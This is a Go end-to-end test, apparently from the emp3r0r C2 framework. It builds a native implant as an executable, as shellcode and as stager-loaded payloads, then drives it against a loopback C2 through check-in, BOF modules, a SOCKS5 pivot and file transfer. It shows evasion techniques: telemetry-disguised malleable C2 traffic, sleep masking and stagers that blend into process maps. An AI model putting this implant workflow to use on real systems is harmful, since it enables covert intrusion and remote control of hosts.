//go:build linux && cgo

package shellcode_stager

import (
	"bytes"
	"context"
	"debug/elf"
	"encoding/base64"
	"fmt"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/fxamacker/cbor/v2"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/api/client"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/agents"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/network"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/paths"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/wireguard"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/builder"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/config"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/controllers"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/jobs"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/modules"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/server"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
	"github.com/jm33-m0/emp3r0r/core/internal/transport"
	"github.com/jm33-m0/emp3r0r/core/lib/crypto"
	"github.com/jm33-m0/emp3r0r/core/lib/logging"
	"github.com/jm33-m0/emp3r0r/core/lib/util"
)

// TestCAgentEndToEnd drives the native C agent against the real Go C2 in every
// deliverable form: it builds core/c_agent's reference agent (executable,
// malasada raw PIC and a locally embedded PIC loaded by stager_linux) with an
// encrypted config generated at build time, runs it, and requires a full
// check-in, a command round-trip and transparent memfs file IO. This is the C
// agent's real-world interoperability test.
func TestCAgentEndToEndMbedTLS(t *testing.T) {
	requireCAgentE2E(t)
	tmpDir := t.TempDir()
	c2HTTPPortStr := setupCAgentWorkspace(t, tmpDir)
	tlsPort := live.RuntimeConfig.CCH2Port

	coreDir, err := filepath.Abs(filepath.Join("..", "..", ".."))
	if err != nil {
		t.Fatalf("resolve core dir: %v", err)
	}
	live.EmpDataDir = coreDir
	live.EmpWorkSpace = tmpDir
	ccAddr := "https://127.0.0.1:" + tlsPort
	libc := cAgentTestLibc()
	dynload := "auto"
	if libc == "musl" {
		dynload = "public"
	}
	pollInterval, jitter := 5, 20
	res, err := builder.GenerateCAgentWorkflow(
		builder.AgentConfig{
			CCAddress:    &ccAddr,
			PollInterval: &pollInterval,
			Jitter:       &jitter,
		},
		builder.CAgentProviders{
			Dynload: dynload, Glibc: "2.17", Format: "exe", Libc: libc,
			Crypto: "mbedtls", Gzip: "miniz", Transport: "mbedtls", Resolver: "system",
		},
		func(u string) (string, error) { return signUUID(u, transport.CaKeyFile) },
	)
	if err != nil {
		t.Fatalf("GenerateCAgentWorkflow(mbedtls): %v", err)
	}
	defer startCAgentC2(t, c2HTTPPortStr)()

	var agentOut bytes.Buffer
	cmd := exec.Command(res.OutputFile)
	cmd.Env = append(os.Environ(), "HOME="+tmpDir)
	cmd.Stdout = &agentOut
	cmd.Stderr = &agentOut
	if err := cmd.Start(); err != nil {
		t.Fatalf("start mbedtls C agent: %v", err)
	}
	defer func() { _ = cmd.Process.Kill() }()
	doneChan := make(chan error, 1)
	go func() { doneChan <- cmd.Wait() }()

	agent := waitForCAgentCheckin(t, doneChan, &agentOut, 60*time.Second)
	if got := runC2Command(t, agent, doneChan, &agentOut, fmt.Sprintf("%s --interval 7 --jitter 10", def.C2CmdSetSleep)); !strings.Contains(got, "interval=7s jitter=10%") {
		t.Fatalf("mbedtls !set_sleep output = %q", got)
	}
}

func TestCAgentEndToEnd(t *testing.T) {
	formats := []string{"exe", "shellcode", "local-pic", "local-exe", "local-so"}
	if cAgentTestLibc() == "musl" {
		// malasada's stage0 resolves glibc's ld-linux by hardcoded path, so the
		// raw PIC/local formats are glibc-only; musl covers the executable.
		formats = []string{"exe"}
	}
	for _, format := range formats {
		t.Run(format, func(t *testing.T) {
			runCAgentEndToEnd(t, format)
		})
	}
}

// setupCAgentWorkspace initialises the C2 workspace, certificates and runtime
// config used by the C agent e2e tests. Servers are started separately so a
// test can delay them (for example to observe a sleep-mask cycle first).
func setupCAgentWorkspace(t *testing.T, tmpDir string) string {
	t.Helper()
	c2PortStr, c2HTTPPortStr := freePortPair(t)

	live.EmpWorkSpace = tmpDir
	live.IsServer = true
	transport.EmpWorkSpace = tmpDir
	transport.CaCrtFile = filepath.Join(tmpDir, "ca-cert.pem")
	transport.CaKeyFile = filepath.Join(tmpDir, "ca-key.pem")
	transport.ServerCrtFile = filepath.Join(tmpDir, "server-cert.pem")
	transport.ServerKeyFile = filepath.Join(tmpDir, "server-key.pem")
	live.EmpConfigFile = filepath.Join(tmpDir, "emp3r0r.json")

	if err := config.InitCertsAndConfig(); err != nil {
		t.Fatalf("init certs and config: %v", err)
	}
	if err := config.GenC2Certs("127.0.0.1"); err != nil {
		t.Fatalf("generate C2 certs: %v", err)
	}
	caCertData, err := os.ReadFile(transport.CaCrtFile)
	if err != nil {
		t.Fatalf("read CA cert: %v", err)
	}
	transport.SetCACrtPEM(caCertData)

	routes := def.C2Routing{
		Checkin: "c2-checkin",
		Msg:     "c2-msg",
		FTP:     "c2-ftp",
		WWW:     "c2-www",
		Proxy:   "c2-proxy",
	}
	malleableCfg := def.MalleableHTTPConfig{
		C2Path:        "/api/v1/telemetry",
		SessionHeader: "Cookie",
		SessionValue:  "sessionID=%s",
		InitHeader:    "Cookie",
		InitValue:     "init=1",
		CloseHeader:   "Cookie",
		CloseValue:    "close=1",
	}
	live.SetRuntimeConfig(&def.Config{
		CCH2Port:      c2PortStr,
		CCHTTPPort:    c2HTTPPortStr,
		C2ChannelMode: def.C2ChannelModePlainHTTP,
		CAPEM:         string(caCertData),
		C2Routes:      routes,
		MalleableC2:   malleableCfg,
	})
	live.ClearAgents()
	time.Sleep(100 * time.Millisecond)
	return c2HTTPPortStr
}

// startCAgentC2 starts the real C2 servers for the C agent e2e tests and
// returns a cleanup function.
func startCAgentC2(t *testing.T, c2HTTPPortStr string) func() {
	t.Helper()
	server.OPERATORS.Store("dummy", nil)
	if network.EmpTLSServer != nil {
		network.EmpTLSServer.Shutdown(network.EmpTLSServerCtx)
		time.Sleep(500 * time.Millisecond)
	}
	go server.StartC2AgentTLSServer()
	go server.StartC2HTTPServer()
	waitForC2Listener(t, fmt.Sprintf("127.0.0.1:%s", c2HTTPPortStr))
	return func() {
		network.StopEmpServers()
	}
}

// requireCAgentE2E centralises the environment gates shared by the C agent e2e
// tests.
func requireCAgentE2E(t *testing.T) {
	t.Helper()
	if os.Getenv("CGO_ENABLED") != "1" {
		t.Skip("Skipping test: CGO_ENABLED is not set to 1")
	}
	if os.Getenv("EMP3R0R_RACE_ON") == "1" {
		t.Skip("Skipping test: race detector is enabled")
	}
	if _, err := exec.LookPath("zig"); err != nil {
		t.Skipf("zig is required to build the C agent (the project compiler): %v", err)
	}
}

// runCAgentEndToEnd is the shared body for one agent format. format selects the
// artifact the builder produces (exe or shellcode) or a local-stager variant
// (raw PIC, hosted executable or shared object) and how it is launched.
func runCAgentEndToEnd(t *testing.T, format string) {
	requireCAgentE2E(t)
	// The C2 half is this test binary; the plain-HTTP server is the C agent's
	// transport, so the h2conn channel is not needed here.

	tmpDir, err := os.MkdirTemp("", "c_agent_e2e_*")
	if err != nil {
		t.Fatalf("create temp dir: %v", err)
	}
	defer os.RemoveAll(tmpDir)

	c2HTTPPortStr := setupCAgentWorkspace(t, tmpDir)

	// Build through the real operator path: config rendering, writable-source
	// staging and the zig build are all exercised.
	var agentArgv []string
	if strings.HasPrefix(format, "local-") {
		// Build the same malasada PIC the shellcode test uses, then embed it in
		// a stager that has no downloader/transport at all. Exercise every
		// stager output format: flat PIC, hosted ELF and shared object.
		stagerFormat := strings.TrimPrefix(format, "local-")
		switch stagerFormat {
		case "pic":
			stagerFormat = "raw"
		case "exe":
			stagerFormat = "executable"
		}
		res := buildCAgentResult(t, tmpDir, "shellcode", true)
		agentArgv = buildLocalStager(t, tmpDir, res.OutputFile, stagerFormat)
		if format == "local-exe" || format == "local-so" {
			// Hosted stager artifacts must be ASLR-capable PIE/ET_DYN, not a
			// fixed-address executable that stands out in /proc/self/maps.
			stagerPath := agentArgv[0]
			if format == "local-so" {
				stagerPath = agentArgv[1]
			}
			f, err := elf.Open(stagerPath)
			if err != nil {
				t.Fatalf("open %s stager: %v", format, err)
			}
			typ := f.Type
			_ = f.Close()
			if typ != elf.ET_DYN {
				t.Fatalf("%s stager ELF type = %v, want ET_DYN", format, typ)
			}
		}
	} else {
		agentArgv = buildCAgent(t, tmpDir, format)
	}

	// --- Start the real C2 ---
	defer startCAgentC2(t, c2HTTPPortStr)()

	// --- Run the C agent ---
	var agentOut bytes.Buffer
	cmd := exec.Command(agentArgv[0], agentArgv[1:]...)
	cmd.Env = append(os.Environ(), "HOME="+tmpDir)
	cmd.Stdout = &agentOut
	cmd.Stderr = &agentOut
	if err := cmd.Start(); err != nil {
		t.Fatalf("start C agent: %v", err)
	}
	defer func() { _ = cmd.Process.Kill() }()
	doneChan := make(chan error, 1)
	go func() { doneChan <- cmd.Wait() }()

	// --- Wait for check-in ---
	agent := waitForCAgentCheckin(t, doneChan, &agentOut, 60*time.Second)

	// The C agent must report the same identity fields as the Go agent. GOOS is
	// what lets the C2 dispatch modules (BOFs refuse to run without it).
	if agent.GOOS != "linux" {
		t.Fatalf("agent.GOOS = %q, want linux", agent.GOOS)
	}
	if agent.GOArch == "" {
		t.Fatalf("agent.GOArch is empty: %+v", agent)
	}
	missing := []string{}
	for name, v := range map[string]string{
		"OS": agent.OS, "Kernel": agent.Kernel, "Arch": agent.Arch,
		"Hostname": agent.Hostname, "Name": agent.Name, "User": agent.User,
		"Version": agent.Version, "CWD": agent.CWD,
		"Transport": agent.Transport,
	} {
		if v == "" {
			missing = append(missing, name)
		}
	}
	if len(missing) > 0 {
		t.Fatalf("agent info missing fields %v:\n%+v", missing, agent)
	}
	if agent.Process == nil || agent.Process.PID <= 0 || agent.Process.Cmdline == "" {
		t.Fatalf("agent process facts missing: %+v", agent.Process)
	}
	if len(agent.IPs) == 0 {
		t.Fatal("agent reported no local interface address")
	}
	// Every agent reports its own removal deadline. The C agent derives it
	// from its interval and poll window when no explicit override is set.
	if wantGrace := 12; agent.OfflineGrace != wantGrace {
		t.Fatalf("agent OfflineGrace = %d, want %d", agent.OfflineGrace, wantGrace)
	}

	// --- BOF execution: dispatch the `hello_linux` coff module, exactly like
	// the operator console does. The operator message tunnel serves the module
	// download over the www route. ---
	hostBOFModules(t, agent)
	// Bind the operator service to loopback: the test host has no WireGuard
	// address, and loopback makes the C2 trust the operator_session header.
	origWGServerIP := wireguard.WgServerIP
	wireguard.WgServerIP = "127.0.0.1"
	t.Cleanup(func() { wireguard.WgServerIP = origWGServerIP })
	// Probe for a free port: a random one can collide with a listener left by an
	// earlier subtest, which aborts the run with a bind error.
	opPort := freeLoopbackPort(t)
	go server.StartOperatorServer(opPort)
	waitForC2Listener(t, fmt.Sprintf("127.0.0.1:%d", opPort))
	// The www relay needs exactly one online operator; drop the placeholder the
	// check-in phase used so only the test operator remains.
	server.OPERATORS.Delete("dummy")
	startCAgentOperator(t, opPort)

	// Filesystem and identity commands are BOF modules. Register the repository
	// modules so their objects can be built and hosted on first dispatch.
	coreDir, err := filepath.Abs(filepath.Join("..", "..", ".."))
	if err != nil {
		t.Fatalf("resolve core dir: %v", err)
	}
	live.ModuleDirs = []string{filepath.Join(coreDir, "modules")}
	modules.InitModules()
	modules.CmdSender = controllers.ExecuteCommand

	// --- Filesystem and identity commands, all through BOFs ---
	if got := runFsBOF(t, agent, doneChan, &agentOut, "ls", ""); !strings.Contains(got, "c_agent_e2e_test.go") {
		t.Fatalf("ls output = %q", got)
	}
	if got := runFsBOF(t, agent, doneChan, &agentOut, "pwd", ""); !strings.Contains(got, string(filepath.Separator)) {
		t.Fatalf("pwd output = %q", got)
	}
	if got := runFsBOF(t, agent, doneChan, &agentOut, "cd", "/tmp"); !strings.Contains(got, "/tmp") {
		t.Fatalf("cd output = %q", got)
	}
	if got := runFsBOF(t, agent, doneChan, &agentOut, "pwd", ""); !strings.Contains(got, "/tmp") {
		t.Fatalf("pwd after cd = %q", got)
	}
	probePath := filepath.Join(tmpDir, "c_agent_platform_probe.txt")
	if err := os.WriteFile(probePath, []byte("c-agent-platform-parity"), 0o600); err != nil {
		t.Fatalf("write platform probe: %v", err)
	}
	if got := strings.TrimSpace(runFsBOF(t, agent, doneChan, &agentOut, "cat", probePath)); got != "c-agent-platform-parity" {
		t.Fatalf("cat output = %q", got)
	}
	// Exercise mutating filesystem BOFs (mkdir, cp, mv, rm) and native !ls_dir.
	subDir := filepath.Join(tmpDir, "fs_mut_dir")
	if got := runFsBOF(t, agent, doneChan, &agentOut, "mkdir", subDir); !strings.Contains(got, "Mkdir") {
		t.Fatalf("mkdir output = %q", got)
	}
	cpDst := filepath.Join(subDir, "copied.txt")
	mvDst := filepath.Join(subDir, "moved.txt")
	if got := runFsBOFPair(t, agent, doneChan, &agentOut, "cp", probePath, cpDst); !strings.Contains(got, "copied") {
		t.Fatalf("cp output = %q", got)
	}
	if got := runFsBOFPair(t, agent, doneChan, &agentOut, "mv", cpDst, mvDst); !strings.Contains(got, "moved") {
		t.Fatalf("mv output = %q", got)
	}
	var dentries []util.Dentry
	lsDirRaw := runC2Command(t, agent, doneChan, &agentOut, fmt.Sprintf("%s --path %s", def.C2CmdListDir, strconv.Quote(subDir)))
	if err := cbor.Unmarshal([]byte(lsDirRaw), &dentries); err != nil {
		t.Fatalf("!ls_dir output is not []util.Dentry CBOR: %v", err)
	}
	foundMoved := false
	for _, de := range dentries {
		if de.Name == "moved.txt" {
			foundMoved = true
		}
	}
	if !foundMoved {
		t.Fatalf("!ls_dir missing moved.txt: %+v", dentries)
	}
	if got := runFsBOF(t, agent, doneChan, &agentOut, "rm", subDir); !strings.Contains(got, "Deleted") {
		t.Fatalf("rm output = %q", got)
	}
	if _, err := os.Stat(subDir); !os.IsNotExist(err) {
		t.Fatalf("rm did not delete %s (stat err=%v)", subDir, err)
	}
	// Verify live sleep retuning and exec-disabled enforcement.
	if got := runC2Command(t, agent, doneChan, &agentOut, fmt.Sprintf("%s --interval 6 --jitter 15", def.C2CmdSetSleep)); !strings.Contains(got, "interval=6s jitter=15%") {
		t.Fatalf("!set_sleep output = %q", got)
	}
	if got := runC2Command(t, agent, doneChan, &agentOut, "exec --cmd id"); !strings.Contains(got, "unsupported command") {
		t.Fatalf("exec must be disabled on C agent, got %q", got)
	}
	if got := strings.TrimSpace(runFsBOF(t, agent, doneChan, &agentOut, "whoami", "")); got == "" {
		t.Fatalf("whoami returned no user")
	}
	var stat util.FileStat
	if err := cbor.Unmarshal([]byte(runFsBOF(t, agent, doneChan, &agentOut, "stat", probePath)), &stat); err != nil {
		t.Fatalf("stat output is not util.FileStat CBOR: %v", err)
	}
	if stat.Size != int64(len("c-agent-platform-parity")) {
		t.Fatalf("stat size = %d", stat.Size)
	}

	inv := def.ResolvedInvocation{Coff: &def.ResolvedCoffInvocation{
		Export: "go",
		Args:   []def.ResolvedCoffArg{{WireType: "z", Value: "BOF Tester"}},
	}}
	invBytes, err := cbor.Marshal(inv)
	if err != nil {
		t.Fatalf("marshal invocation: %v", err)
	}
	invB64 := base64.StdEncoding.EncodeToString(invBytes)
	checksum := crypto.SHA256SumFile(filepath.Join(paths.WWWRoot, "hello_linux_rv.gz"))
	customCmd := fmt.Sprintf(
		"!custom_module --mod_name hello_linux --type rv --file_to_download hello_linux_rv.gz --checksum %s --invocation %s",
		checksum, strconv.Quote(invB64))
	if got := runC2Command(t, agent, doneChan, &agentOut, customCmd); !strings.Contains(got, "Hello BOF Tester!") {
		t.Fatalf("custom_module output = %q\nAgent output:\n%s", got, agentOut.String())
	}

	// Default Linux C agents build with BOF=0, RVVM=1, so native --type coff
	// dispatch must be rejected cleanly.
	rejectedCoffCmd := fmt.Sprintf(
		"!custom_module --mod_name hello_linux --type coff --file_to_download hello_linux_rv.gz --checksum %s --invocation %s",
		checksum, strconv.Quote(invB64))
	if got := runC2Command(t, agent, doneChan, &agentOut, rejectedCoffCmd); !strings.Contains(got, "unsupported module type") {
		t.Fatalf("BOF=0 coff rejection output = %q, want unsupported module type\nAgent output:\n%s", got, agentOut.String())
	}

	// --- SOCKS5 pivot: real C2 listener, real relay ---
	// Runs on the plain executable and on the stager-delivered agent whose
	// sleep mask is bound: the relay must keep the mask off while it runs.
	pivotRan := false
	if format == "exe" || format == "local-exe" {
		pivotRan = runSocks5PivotCheck(t, agent, doneChan, &agentOut)
	}

	// --- File transfer: real module dispatch, both directions, 70 MiB ---
	// The stager-delivered agent gets a masked-sleep cycle first, so the host
	// bridge is proven to survive the mask; the size sweep itself is not
	// duplicated for it unless a single size was requested.
	switch {
	case format == "exe":
		runFileTransferChecks(t, agent, doneChan, &agentOut, false)
	case format == "local-exe" && os.Getenv("EMP3R0R_E2E_SIZE") != "":
		runFileTransferChecks(t, agent, doneChan, &agentOut, true)
	}

	// Regression: SA_linux BOFs with no parameters marshal a nil Args slice as
	// CBOR null, and their BeaconDataParse callers expect the packed buffer to
	// start with a body-length prefix. RVVM runs the same guest on glibc and musl.
	rvBofInv := def.ResolvedInvocation{Coff: &def.ResolvedCoffInvocation{Export: "go"}}
	rvBofBytes, err := cbor.Marshal(rvBofInv)
	if err != nil {
		t.Fatalf("marshal rv BOF invocation: %v", err)
	}
	rvBofB64 := base64.StdEncoding.EncodeToString(rvBofBytes)
	rvBofChecksum := crypto.SHA256SumFile(filepath.Join(paths.WWWRoot, "sa_linux_pwd_rv.gz"))
	rvBofCmd := fmt.Sprintf(
		"!custom_module --mod_name sa_linux_pwd_rv --type rv --file_to_download sa_linux_pwd_rv.gz --checksum %s --invocation %s",
		rvBofChecksum, strconv.Quote(rvBofB64))
	if got := runC2Command(t, agent, doneChan, &agentOut, rvBofCmd); !strings.Contains(got, "/tmp") {
		t.Fatalf("rv BOF custom_module output = %q\nAgent output:\n%s", got, agentOut.String())
	}

	catFile := filepath.Join(tmpDir, "sa-linux-cat.txt")
	if err := os.WriteFile(catFile, []byte("sa-linux-cat-ok"), 0o600); err != nil {
		t.Fatalf("write SA cat input: %v", err)
	}
	catInv := def.ResolvedInvocation{Coff: &def.ResolvedCoffInvocation{
		Export: "go",
		Args:   []def.ResolvedCoffArg{{WireType: "z", Value: catFile}},
	}}
	catBytes, err := cbor.Marshal(catInv)
	if err != nil {
		t.Fatalf("marshal SA cat invocation: %v", err)
	}
	catB64 := base64.StdEncoding.EncodeToString(catBytes)
	catChecksum := crypto.SHA256SumFile(filepath.Join(paths.WWWRoot, "sa_linux_cat_rv.gz"))
	catCmd := fmt.Sprintf(
		"!custom_module --mod_name sa_linux_cat_rv --type rv --file_to_download sa_linux_cat_rv.gz --checksum %s --invocation %s",
		catChecksum, strconv.Quote(catB64))
	if got := runC2Command(t, agent, doneChan, &agentOut, catCmd); !strings.Contains(got, "sa-linux-cat-ok") {
		t.Fatalf("SA cat rv custom_module output = %q\nAgent output:\n%s", got, agentOut.String())
	}

	// A masked agent must not check in on every wake-up. The C2 keeps it
	// listed through its grace and the agent reuses the message tunnel, so the
	// persisted connection count stays at the initial enrollment. A pivot adds
	// one check-in for each poll-profile change: the agent reports the tuned
	// profile (and the restored one) so the C2's removal deadline matches what
	// the agent is actually running.
	wantMaxCheckins := 2 // initial enrollment + 1 check-in triggered by !set_sleep
	if pivotRan {
		wantMaxCheckins += 2
	}
	stored, err := agents.GetStoredAgent(agent.UUID)
	if err != nil {
		t.Fatalf("read stored agent: %v", err)
	}
	if stored == nil {
		t.Fatal("agent was removed from the database")
	}
	if stored.ConnectionCount < 1 || stored.ConnectionCount > wantMaxCheckins {
		t.Fatalf("agent checked in %d times; expected 1 (initial enrollment) plus at most %d for pivot profile changes",
			stored.ConnectionCount, wantMaxCheckins-1)
	}
}

// waitForCAgentCheckin waits until the C2 records a live C agent session.
func waitForCAgentCheckin(t *testing.T, doneChan <-chan error, agentOut *bytes.Buffer, timeout time.Duration) *def.Emp3r0rAgent {
	t.Helper()
	var agent *def.Emp3r0rAgent
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		live.RangeAgents(func(rec *live.AgentRecord) bool {
			if rec.Agent.Tag != "" && rec.Control != nil && rec.Control.Conn != nil {
				agent = rec.Agent
				return false
			}
			return true
		})
		if agent != nil {
			break
		}
		select {
		case werr := <-doneChan:
			t.Fatalf("C agent exited before check-in: %v.\nOutput:\n%s", werr, agentOut.String())
		default:
		}
		time.Sleep(100 * time.Millisecond)
	}
	if agent == nil {
		t.Fatalf("C agent did not check in within %v.\nOutput:\n%s", timeout, agentOut.String())
	}
	logging.Successf("C agent checked in: tag=%s", agent.Tag)
	return agent
}

// cAgentConnected reports whether the C2 has a live message tunnel for agent.
func cAgentConnected(agent *def.Emp3r0rAgent) bool {
	rec, ok := live.LookupAgent(agent.UUID)
	return ok && rec.Control != nil && rec.Control.Conn != nil
}

// runFsBOF runs one filesystem command the way the operator console does: BOF
// modules for the user-facing commands, the native agent handler for the
// internal `!stat` plumbing, and the SA BOF for whoami. It waits for the job
// result.
func runFsBOF(t *testing.T, agent *def.Emp3r0rAgent, doneChan <-chan error, agentOut *bytes.Buffer, command, path string) string {
	t.Helper()
	if command == "ls" && path == "" {
		path = "."
	}
	if command == "whoami" {
		module := "sa_linux_whoami"
		if agent.GOOS == "windows" {
			module = "whoami"
		}
		jobID, err := modules.DispatchModule(agent, module, nil)
		if err != nil {
			t.Fatalf("dispatch %s: %v", command, err)
		}
		res, err := live.WaitCmdResult(jobID, 60*time.Second)
		if err != nil {
			t.Fatalf("%s: %v\nAgent output:\n%s", command, err, agentOut.String())
		}
		return res
	}
	if command == "stat" {
		// !stat is operator plumbing, not a BOF: the agent encodes util.FileStat
		// natively, exactly as ftp.StatFile asks for it.
		return runC2Command(t, agent, doneChan, agentOut,
			fmt.Sprintf("%s --path %s", def.C2CmdStat, strconv.Quote(path)))
	}

	flags := map[string]string{}
	switch command {
	case "cd", "ls", "cat", "mkdir", "rm":
		flags["dst"] = path
	}
	jobID, err := modules.DispatchFs(agent, command, flags)
	if err != nil {
		t.Fatalf("dispatch %s: %v", command, err)
	}
	res, err := live.WaitCmdResult(jobID, 60*time.Second)
	if err != nil {
		select {
		case werr := <-doneChan:
			t.Fatalf("%s: agent exited: %v.\nOutput:\n%s", command, werr, agentOut.String())
		default:
		}
		t.Fatalf("%s: %v\nAgent output:\n%s", command, err, agentOut.String())
	}
	logging.Successf("C agent fs %q output: %q", command, res)
	return res
}

func runFsBOFPair(t *testing.T, agent *def.Emp3r0rAgent, doneChan <-chan error, agentOut *bytes.Buffer, command, src, dst string) string {
	t.Helper()
	jobID, err := modules.DispatchFs(agent, command, map[string]string{"src": src, "dst": dst})
	if err != nil {
		t.Fatalf("dispatch %s: %v", command, err)
	}
	res, err := live.WaitCmdResult(jobID, 60*time.Second)
	if err != nil {
		select {
		case werr := <-doneChan:
			t.Fatalf("%s: agent exited: %v.\nOutput:\n%s", command, werr, agentOut.String())
		default:
		}
		t.Fatalf("%s: %v\nAgent output:\n%s", command, err, agentOut.String())
	}
	return res
}

// runC2Command sends one command to the C agent and waits for its response.
// The agent closes its tunnel while sleeping, so wait for the next masked
// wake-up/reconnect instead of requiring a tunnel at the instant of the call.
func runC2Command(t *testing.T, agent *def.Emp3r0rAgent, doneChan <-chan error, agentOut *bytes.Buffer, cmd string) string {
	t.Helper()
	job := jobs.CreateJob(cmd, "command", agent.Tag)
	cmdID := job.ID
	live.CmdTime.Store(cmdID, time.Now())
	deadline := time.Now().Add(30 * time.Second)
	for {
		if cAgentConnected(agent) {
			if err := agents.SendCmd(cmd, cmdID, agent); err == nil {
				break
			}
		}
		if time.Now().After(deadline) {
			t.Fatalf("send %q to C agent: no live tunnel", cmd)
		}
		select {
		case werr := <-doneChan:
			t.Fatalf("C agent exited while sending %q: %v.\nOutput:\n%s", cmd, werr, agentOut.String())
		default:
			time.Sleep(100 * time.Millisecond)
		}
	}
	for i := 0; i < 30; i++ {
		if res, ok := live.CmdResults.Load(cmdID); ok {
			if out, _ := res.(string); out != "" {
				logging.Successf("C agent %q output: %q", cmd, out)
				return out
			}
		}
		select {
		case werr := <-doneChan:
			t.Fatalf("C agent exited while running %q: %v.\nOutput:\n%s", cmd, werr, agentOut.String())
		default:
		}
		time.Sleep(1 * time.Second)
	}
	t.Fatalf("no output for %q.\nOutput:\n%s", cmd, agentOut.String())
	return ""
}

// buildCAgent builds core/c_agent's reference agent with the encrypted CBOR
// config and magic string rendered as a C translation unit (lib/cagent).
// Nothing is patched after linking: the Makefile compiles the exact config for
// this target.
// hostBOFModules builds the Linux BOF and its loader and hosts them as
// `<name>.amd64.gz` under paths.WWWRoot, the way the C2 hosts a module.
func hostBOFModules(t *testing.T, agent *def.Emp3r0rAgent) {
	t.Helper()
	coreDir, err := filepath.Abs(filepath.Join("..", "..", ".."))
	if err != nil {
		t.Fatalf("resolve core dir: %v", err)
	}
	ww := t.TempDir()
	paths.WWWRoot = ww
	buildModule := func(moduleDir string, extraArgs ...string) {
		// -B forces a rebuild: the module Makefiles have no libc in their
		// dependency graph, so a switch (e.g. glibc <-> musl) must not reuse a
		// stale object from a previous run.
		args := append([]string{"-B", "-C", filepath.Join(coreDir, moduleDir)}, extraArgs...)
		build := exec.Command("make", args...)
		if out, berr := build.CombinedOutput(); berr != nil {
			t.Skipf("build %s: %v\n%s", moduleDir, berr, out)
		}
	}
	publish := func(srcPath, hosted string) {
		data, rerr := os.ReadFile(srcPath)
		if rerr != nil {
			t.Fatalf("read %s: %v", srcPath, rerr)
		}
		gz, cerr := util.Compress(data)
		if cerr != nil {
			t.Fatalf("compress %s: %v", srcPath, cerr)
		}
		if werr := os.WriteFile(filepath.Join(ww, hosted), gz, 0o600); werr != nil {
			t.Fatalf("host %s: %v", hosted, werr)
		}
		// The C2 authorizes the agent's fetch by an agent-scoped key; the
		// operator side looks the file up by its local name. The test runs the
		// C2 and the operator in one process, so both entries share a registry.
		dl := &network.WWWDownload{
			Name:            hosted,
			AgentUUID:       agent.UUID,
			OperatorSession: "c-agent-test-operator",
		}
		network.WWWDownloads.Store(network.LocalWWWDownloadKey(hosted), dl)
		network.WWWDownloads.Store(network.WWWDownloadKey(agent.UUID, hosted), dl)
	}
	// The RV32 interpreter is compiled into the default Linux C agent (BOF=0,
	// RVVM=1). Guest payloads are architecture- and libc-independent; link each
	// RV32 object with the guest entry shim exactly as the C2 does, with zero
	// coffloader_linux dependency.
	buildModule("modules/hello_linux")
	buildModule("modules/SA_linux")
	shimDir := filepath.Join(coreDir, "internal", "cc", "modules", "rvguest")
	linkAndPublishRV := func(objPath, binName, hosted string) {
		t.Helper()
		rvGuest := filepath.Join(t.TempDir(), binName)
		link := exec.Command("zig", "build-exe",
			"-target", "riscv32-linux-musl", "-mcpu=generic_rv32+a",
			"-static", "-O", "ReleaseSmall", "-fno-entry", "-fstrip", "-lc",
			"-T", filepath.Join(shimDir, "guest.ld"),
			filepath.Join(shimDir, "main.c"),
			objPath,
			"-femit-bin="+rvGuest)
		if out, lerr := link.CombinedOutput(); lerr != nil {
			t.Skipf("link RV32 guest %s: %v\n%s", binName, lerr, out)
		}
		publish(rvGuest, hosted)
	}
	linkAndPublishRV(filepath.Join(coreDir, "modules", "hello_linux", "hello_linux.rv.o"), "hello_linux.rv", "hello_linux_rv.gz")
	linkAndPublishRV(filepath.Join(coreDir, "modules", "SA_linux", "SA", "src", "pwd.rv.o"), "pwd.rv", "sa_linux_pwd_rv.gz")
	linkAndPublishRV(filepath.Join(coreDir, "modules", "SA_linux", "SA", "src", "cat.rv.o"), "cat.rv", "sa_linux_cat_rv.gz")
}

// freeLoopbackPort reserves and releases a loopback port so the operator
// service can bind it without racing another listener.
// freePortPair reserves and releases two consecutive loopback ports for the
// TLS frontend and the plain-HTTP endpoint. A random port collides with a
// listener an earlier subtest has not shut down yet.
func freePortPair(t *testing.T) (string, string) {
	t.Helper()
	for attempt := 0; attempt < 64; attempt++ {
		first, ok := tryFreePort(t)
		if !ok {
			continue
		}
		if _, ok := tryFreePortOn(t, first+1); !ok {
			continue
		}
		return fmt.Sprintf("%d", first), fmt.Sprintf("%d", first+1)
	}
	t.Fatalf("no free port pair for the C2 endpoints")
	return "", ""
}

func tryFreePort(t *testing.T) (int, bool) {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		return 0, false
	}
	port := l.Addr().(*net.TCPAddr).Port
	_ = l.Close()
	return port, true
}

func tryFreePortOn(t *testing.T, port int) (int, bool) {
	t.Helper()
	if port > 65535 {
		return 0, false
	}
	l, err := net.Listen("tcp", fmt.Sprintf("127.0.0.1:%d", port))
	if err != nil {
		return 0, false
	}
	_ = l.Close()
	return port, true
}

func freeLoopbackPort(t *testing.T) int {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("probe free port: %v", err)
	}
	port := l.Addr().(*net.TCPAddr).Port
	_ = l.Close()
	return port
}

// startCAgentOperator connects a minimal operator message tunnel to the C2 and
// serves WWW relay requests (module downloads) from paths.WWWRoot, mirroring
// the operator console's handleWWWRelayMessage.
func startCAgentOperator(t *testing.T, opPort int) {
	t.Helper()
	client.RootURL = fmt.Sprintf("http://127.0.0.1:%d", opPort)
	client.SessionID = "c-agent-test-operator"
	client.HTTPClient = &http.Client{
		Timeout:   10 * time.Second,
		Transport: &http.Transport{DialContext: wireguard.DialContext},
	}

	// Use one explicit tunnel for this subtest instead of the global
	// StartMessageTunnel loop. The loop reconnects forever to a stale operator
